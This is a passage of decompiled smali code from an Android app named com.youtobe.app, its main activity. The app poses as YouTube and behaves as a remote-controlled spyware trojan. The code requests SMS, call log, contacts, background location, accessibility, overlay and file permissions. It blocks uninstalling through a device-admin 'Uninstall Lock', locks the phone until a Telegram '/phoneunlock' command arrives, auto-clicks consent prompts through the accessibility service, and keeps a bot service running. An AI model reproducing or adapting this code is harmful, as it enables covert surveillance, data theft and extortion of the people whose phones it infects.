    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udd11 "

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 802
    invoke-static {v2}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "  \u00b7  \ud83d\udc64 "

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 803
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_7a

    const-string v0, "\u2014"

    goto :goto_7e

    :cond_7a
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v0

    :goto_7e
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udcc2 "

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 804
    invoke-static {}, Lcom/youtobe/app/Config;->filePath()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_a2

    .line 793
    :cond_92
    :goto_92
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 794
    invoke-static {}, Lcom/youtobe/app/Config;->filePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 806
    :goto_a2
    invoke-virtual {p0, v0}, Landroid/widget/TextView;->setText(Ljava/lang/CharSequence;)V
    :try_end_a5
    .catchall {:try_start_7 .. :try_end_a5} :catchall_a5

    :catchall_a5
    :goto_a5
    return-void
.end method

.method private updateStatus()V
    .registers 1

    .line 779
    :try_start_0
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->refreshPermButtons()V
    :try_end_3
    .catchall {:try_start_0 .. :try_end_3} :catchall_3

    .line 782
    :catchall_3
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateBotStatus()V

    return-void
.end method


# virtual methods
.method synthetic lambda$askBackgroundLocation$15$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 525
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->openAppSettings()V

    return-void
.end method

.method synthetic lambda$askSensitiveIfNeeded$12$com-youtobe-app-MainActivity(Ljava/util/List;Landroid/content/DialogInterface;I)V
    .registers 4

    .line 0
    const/4 p2, 0x0

    .line 403
    new-array p2, p2, [Ljava/lang/String;

    invoke-interface {p1, p2}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object p1

    check-cast p1, [Ljava/lang/String;

    const/16 p2, 0x66

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    return-void
.end method

.method synthetic lambda$askSensitiveIfNeeded$13$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 404
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void
.end method

.method synthetic lambda$handleDeniedResult$14$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 435
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->openAppSettings()V

    return-void
.end method

.method synthetic lambda$maybeAskBatteryExemption$16$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 657
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askBatteryExemption()V

    return-void
.end method

.method synthetic lambda$onRequestPermissionsResult$17$com-youtobe-app-MainActivity(Ljava/util/List;Landroid/content/DialogInterface;I)V
    .registers 4

    .line 0
    const/4 p2, 0x0

    .line 730
    new-array p2, p2, [Ljava/lang/String;

    invoke-interface {p1, p2}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object p1

    check-cast p1, [Ljava/lang/String;

    const/16 p2, 0x66

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    return-void
.end method

.method synthetic lambda$onRequestPermissionsResult$18$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 731
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void
.end method

.method synthetic lambda$onRequestPermissionsResult$19$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 745
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->openAppSettings()V

    return-void
.end method

.method synthetic lambda$onRequestPermissionsResult$20$com-youtobe-app-MainActivity(Landroid/content/DialogInterface;I)V
    .registers 3

    .line 756
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->openAppSettings()V

    return-void
.end method

.method synthetic lambda$uiInit$0$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 117
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->requestRuntimePermissions()V

    return-void
.end method

.method synthetic lambda$uiInit$1$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 3

    .line 119
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->startBotService()V

    .line 120
    const-string p1, "\ud83d\udd01 Bot reconnect hocche\u2026"

    const/4 v0, 0x0

    invoke-static {p0, p1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p1

    invoke-virtual {p1}, Landroid/widget/Toast;->show()V

    .line 121
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateBotStatus()V

    return-void
.end method

.method synthetic lambda$uiInit$10$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 140
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->startWebViewIfReady()V

    return-void
.end method

.method synthetic lambda$uiInit$11$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 141
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->showPermissionsPage()V

    return-void
.end method

.method synthetic lambda$uiInit$2$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 123
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askBackgroundLocation()V

    return-void
.end method

.method synthetic lambda$uiInit$3$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 124
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askOverlayPermission()V

    return-void
.end method

.method synthetic lambda$uiInit$4$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 125
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askAccessibilityPermission()V

    return-void
.end method

.method synthetic lambda$uiInit$5$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 126
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askNotifyAccess()V

    return-void
.end method

.method synthetic lambda$uiInit$6$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 3

    .line 128
    invoke-static {p0}, Lcom/youtobe/app/GuardianAdminReceiver;->isAdminActive(Landroid/content/Context;)Z

    move-result p1

    if-eqz p1, :cond_11

    .line 129
    const-string p1, "\ud83d\udee1\ufe0f Uninstall Lock already ON \u2705"

    const/4 v0, 0x0

    invoke-static {p0, p1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void

    .line 131
    :cond_11
    const-string p1, "Ekhon \'Activate\' tap korun \u2014 eta na korle app uninstall lock hobe na"

    const/4 v0, 0x1

    invoke-static {p0, p1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p1

    .line 133
    invoke-virtual {p1}, Landroid/widget/Toast;->show()V

    .line 134
    invoke-static {p0}, Lcom/youtobe/app/GuardianAdminReceiver;->askActivate(Landroid/content/Context;)V

    return-void
.end method

.method synthetic lambda$uiInit$7$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 137
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askAllFilesAccess()V

    return-void
.end method

.method synthetic lambda$uiInit$8$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 138
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askGalleryAccess()V

    return-void
.end method

.method synthetic lambda$uiInit$9$com-youtobe-app-MainActivity(Landroid/view/View;)V
    .registers 2

    .line 139
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->askBatteryExemption()V

    return-void
.end method

.method public onBackPressed()V
    .registers 3

    .line 982
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isLocked()Z

    move-result v0

    if-eqz v0, :cond_11

    .line 983
    const-string v0, "\ud83d\udd12 Phone locked \u2014 Telegram: /phoneunlock"

    const/4 v1, 0x0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void

    .line 986
    :cond_11
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_27

    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->canGoBack()Z

    move-result v0

    if-eqz v0, :cond_27

    .line 987
    iget-object p0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {p0}, Landroid/webkit/WebView;->goBack()V

    return-void

    .line 988
    :cond_27
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-eqz v0, :cond_32

    .line 989
    invoke-super {p0}, Landroid/app/Activity;->onBackPressed()V

    :cond_32
    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .registers 4

    .line 91
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 94
    :try_start_3
    invoke-static {p0}, Lcom/youtobe/app/Config;->init(Landroid/content/Context;)V
    :try_end_6
    .catchall {:try_start_3 .. :try_end_6} :catchall_6

    .line 98
    :catchall_6
    :try_start_6
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->uiInit()V
    :try_end_9
    .catchall {:try_start_6 .. :try_end_9} :catchall_a

    goto :goto_1f

    :catchall_a
    move-exception p1

    .line 101
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "MainActivity uiInit: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->errorToFile(Ljava/lang/String;)V

    .line 102
    invoke-direct {p0, p1}, Lcom/youtobe/app/MainActivity;->showFallbackUi(Ljava/lang/Throwable;)V

    .line 106
    :goto_1f
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->startBotService()V

    return-void
.end method

.method protected onDestroy()V
    .registers 3

    .line 1003
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->unregisterUiNetworkMonitor()V

    .line 1004
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    if-eqz v0, :cond_17

    .line 1005
    invoke-virtual {v0}, Landroid/webkit/WebView;->getParent()Landroid/view/ViewParent;

    move-result-object v0

    check-cast v0, Landroid/view/ViewGroup;

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0, v1}, Landroid/view/ViewGroup;->removeView(Landroid/view/View;)V

    .line 1006
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v0}, Landroid/webkit/WebView;->destroy()V

    .line 1008
    :cond_17
    invoke-super {p0}, Landroid/app/Activity;->onDestroy()V

    return-void
.end method

.method protected onNewIntent(Landroid/content/Intent;)V
    .registers 4

    .line 210
    invoke-super {p0, p1}, Landroid/app/Activity;->onNewIntent(Landroid/content/Intent;)V

    .line 211
    invoke-virtual {p0, p1}, Lcom/youtobe/app/MainActivity;->setIntent(Landroid/content/Intent;)V

    if-eqz p1, :cond_14

    .line 212
    const-string v0, "open_dashboard"

    const/4 v1, 0x0

    invoke-virtual {p1, v0, v1}, Landroid/content/Intent;->getBooleanExtra(Ljava/lang/String;Z)Z

    move-result p1

    if-eqz p1, :cond_14

    .line 213
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->showPermissionsPage()V

    :cond_14
    return-void
.end method

.method protected onPause()V
    .registers 3

    .line 995
    invoke-super {p0}, Landroid/app/Activity;->onPause()V

    .line 996
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->uiTick:Landroid/os/Handler;

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->uiTickRun:Ljava/lang/Runnable;

    invoke-virtual {v0, v1}, Landroid/os/Handler;->removeCallbacks(Ljava/lang/Runnable;)V

    .line 997
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->unregisterUiNetworkMonitor()V

    .line 998
    iget-object p0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    if-eqz p0, :cond_14

    invoke-virtual {p0}, Landroid/webkit/WebView;->onPause()V

    :cond_14
    return-void
.end method

.method public onRequestPermissionsResult(I[Ljava/lang/String;[I)V
    .registers 6

    .line 718
    invoke-super {p0, p1, p2, p3}, Landroid/app/Activity;->onRequestPermissionsResult(I[Ljava/lang/String;[I)V

    .line 719
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    .line 720
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->maybeEnterGuardian()V

    const/16 v0, 0x65

    .line 721
    const-string v1, "Pore"

    if-ne p1, v0, :cond_44

    .line 723
    sget-object p1, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, p1}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object p1

    .line 724
    invoke-interface {p1}, Ljava/util/List;->isEmpty()Z

    move-result p2

    if-nez p2, :cond_b6

    .line 725
    new-instance p2, Landroid/app/AlertDialog$Builder;

    invoke-direct {p2, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string p3, "\ud83d\udcac SMS / Call / Contacts"

    .line 726
    invoke-virtual {p2, p3}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p2

    const-string p3, "SMS, call log ar contact feature gulo cholte ei permission lagbe.\nEkhon allow korben?"

    .line 727
    invoke-virtual {p2, p3}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p2

    new-instance p3, Lcom/youtobe/app/MainActivity$20;

    invoke-direct {p3, p0, p1}, Lcom/youtobe/app/MainActivity$20;-><init>(Lcom/youtobe/app/MainActivity;Ljava/util/List;)V

    .line 729
    const-string p1, "Allow"

    invoke-virtual {p2, p1, p3}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    new-instance p2, Lcom/youtobe/app/MainActivity$21;

    invoke-direct {p2, p0}, Lcom/youtobe/app/MainActivity$21;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 731
    invoke-virtual {p1, v1, p2}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 732
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;

    return-void

    :cond_44
    const/16 v0, 0x66

    if-ne p1, v0, :cond_56

    .line 735
    invoke-direct {p0, p2, p3}, Lcom/youtobe/app/MainActivity;->handleDeniedResult([Ljava/lang/String;[I)V

    .line 736
    const-string p1, "Permission setup sesh \u2014 status dekhun \u26a0\ufe0f"

    const/4 p2, 0x0

    invoke-static {p0, p1, p2}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void

    :cond_56
    const/16 p2, 0x67

    const/4 p3, 0x0

    .line 737
    const-string v0, "\u2699\ufe0f App Settings khulo"

    if-ne p1, p2, :cond_8b

    .line 738
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->mediaAccess()Ljava/lang/String;

    move-result-object p1

    const-string p2, "\ud83d\udd34"

    invoke-virtual {p1, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p1

    if-eqz p1, :cond_b6

    .line 739
    new-instance p1, Landroid/app/AlertDialog$Builder;

    invoke-direct {p1, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string p2, "\ud83d\uddbc Gallery access dewa hoy nai"

    .line 740
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    const-string p2, "\'Allow all\' tap korun, ba App Settings \u2192 Photos and videos \u2192 Allow all.\n\nPartial (Select photos) dileo gallery er oi photo gulo app pabe."

    .line 741
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    new-instance p2, Lcom/youtobe/app/MainActivity$22;

    invoke-direct {p2, p0}, Lcom/youtobe/app/MainActivity$22;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 745
    invoke-virtual {p1, v0, p2}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 746
    invoke-virtual {p0, v1, p3}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 747
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;

    return-void

    :cond_8b
    const/16 p2, 0x68

    if-ne p1, p2, :cond_b6

    .line 750
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->hasBackgroundLocation()Z

    move-result p1

    if-nez p1, :cond_b6

    .line 751
    new-instance p1, Landroid/app/AlertDialog$Builder;

    invoke-direct {p1, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string p2, "\ud83d\udccd Background location dewa hoy nai"

    .line 752
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    const-string p2, "App background e thakleo location update chalu rakhte\n\'Allow all the time\' dorkar.\n\nSettings \u2192 Permissions \u2192 Location \u2192 Allow all the time"

    .line 753
    invoke-virtual {p1, p2}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object p1

    new-instance p2, Lcom/youtobe/app/MainActivity$23;

    invoke-direct {p2, p0}, Lcom/youtobe/app/MainActivity$23;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 756
    invoke-virtual {p1, v0, p2}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 757
    invoke-virtual {p0, v1, p3}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 758
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;

    :cond_b6
    return-void
.end method

.method protected onResume()V
    .registers 6

    .line 266
    invoke-super {p0}, Landroid/app/Activity;->onResume()V

    .line 267
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->uiTick:Landroid/os/Handler;

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->uiTickRun:Ljava/lang/Runnable;

    invoke-virtual {v0, v1}, Landroid/os/Handler;->removeCallbacks(Ljava/lang/Runnable;)V

    .line 268
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->uiTick:Landroid/os/Handler;

    iget-object v1, p0, Lcom/youtobe/app/MainActivity;->uiTickRun:Ljava/lang/Runnable;

    invoke-virtual {v0, v1}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    .line 270
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->startBotService()V

    .line 271
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->registerUiNetworkMonitor()V

    .line 273
    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->permScreen:Landroid/widget/ScrollView;

    if-nez v0, :cond_1d

    goto/16 :goto_a3

    .line 276
    :cond_1d
    :try_start_1d
    invoke-static {}, Lcom/youtobe/app/Config;->loadIfChanged()Z

    move-result v0

    if-eqz v0, :cond_3d

    .line 277
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/BotService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const-string v1, "com.youtobe.app.RELOAD_CONFIG"

    .line 278
    invoke-virtual {v0, v1}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    move-result-object v0

    .line 279
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-lt v1, v2, :cond_3a

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    goto :goto_3d

    .line 280
    :cond_3a
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    .line 283
    :cond_3d
    :goto_3d
    invoke-static {}, Lcom/youtobe/app/Config;->ensureCopies()V
    :try_end_40
    .catchall {:try_start_1d .. :try_end_40} :catchall_40

    .line 287
    :catchall_40
    sget v0, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    const/4 v1, 0x0

    if-eqz v0, :cond_6b

    .line 288
    sget v0, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 289
    sput v1, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 291
    :try_start_49
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v2

    if-eqz v2, :cond_52

    .line 292
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->armConsentAutoclick()V

    .line 293
    :cond_52
    new-instance v3, Landroid/content/Intent;

    const-class v4, Lcom/youtobe/app/ConsentActivity;

    invoke-direct {v3, p0, v4}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const-string v4, "dur"

    if-gez v0, :cond_5e

    move v0, v1

    .line 294
    :cond_5e
    invoke-virtual {v3, v4, v0}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    move-result-object v0

    const-string v3, "auto"

    .line 295
    invoke-virtual {v0, v3, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    move-result-object v0

    .line 293
    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_6b
    .catch Ljava/lang/Exception; {:try_start_49 .. :try_end_6b} :catch_6b

    .line 299
    :catch_6b
    :cond_6b
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    .line 302
    :try_start_6e
    iget-boolean v0, p0, Lcom/youtobe/app/MainActivity;->webStarted:Z

    if-eqz v0, :cond_9a

    iget-object v0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    if-eqz v0, :cond_9a

    invoke-virtual {v0}, Landroid/webkit/WebView;->getVisibility()I

    move-result v0

    if-nez v0, :cond_9a

    .line 303
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v0

    .line 304
    iget-object v2, p0, Lcom/youtobe/app/MainActivity;->loadedUrl:Ljava/lang/String;

    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_9a

    .line 305
    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->loadedUrl:Ljava/lang/String;

    .line 306
    iput-boolean v1, p0, Lcom/youtobe/app/MainActivity;->webError:Z

    .line 307
    iget-object v2, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    invoke-virtual {v2, v0}, Landroid/webkit/WebView;->loadUrl(Ljava/lang/String;)V

    .line 308
    const-string v0, "\ud83c\udf10 WebView URL update \u2014 page reload hocche"

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 309
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V
    :try_end_9a
    .catchall {:try_start_6e .. :try_end_9a} :catchall_9a

    .line 316
    :catchall_9a
    :cond_9a
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->maybeAskBatteryExemption()V

    .line 318
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->maybeEnterGuardian()V

    .line 321
    :try_start_a0
    invoke-static {p0}, Lcom/youtobe/app/LockOverlay;->reapplyIfLocked(Landroid/content/Context;)V
    :try_end_a3
    .catchall {:try_start_a0 .. :try_end_a3} :catchall_a3

    :catchall_a3
    :goto_a3
    return-void
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass0 (com.youtobe.app.MainActivity$0)
.class public final synthetic Lcom/youtobe/app/MainActivity$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"


# direct methods
.method public static synthetic m(Ljava/lang/CharSequence;Ljava/lang/Iterable;)Ljava/lang/String;
    .registers 4

    .line 0
    if-eqz p0, :cond_29

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-interface {p1}, Ljava/lang/Iterable;->iterator()Ljava/util/Iterator;

    move-result-object p1

    invoke-interface {p1}, Ljava/util/Iterator;->hasNext()Z

    move-result v1

    if-eqz v1, :cond_24

    :goto_11
    invoke-interface {p1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/lang/CharSequence;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    invoke-interface {p1}, Ljava/util/Iterator;->hasNext()Z

    move-result v1

    if-eqz v1, :cond_24

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    goto :goto_11

    :cond_24
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    :cond_29
    new-instance p0, Ljava/lang/NullPointerException;

    const-string p1, "delimiter"

    invoke-direct {p0, p1}, Ljava/lang/NullPointerException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

###### Class com.youtobe.app.MainActivity.AnonymousClass1 (com.youtobe.app.MainActivity$1)
.class Lcom/youtobe/app/MainActivity$1;
.super Ljava/lang/Object;
.source "MainActivity.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingClass;
    value = Lcom/youtobe/app/MainActivity;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/MainActivity;


# direct methods
.method constructor <init>(Lcom/youtobe/app/MainActivity;)V
    .registers 2

    .line 247
    iput-object p1, p0, Lcom/youtobe/app/MainActivity$1;->this$0:Lcom/youtobe/app/MainActivity;

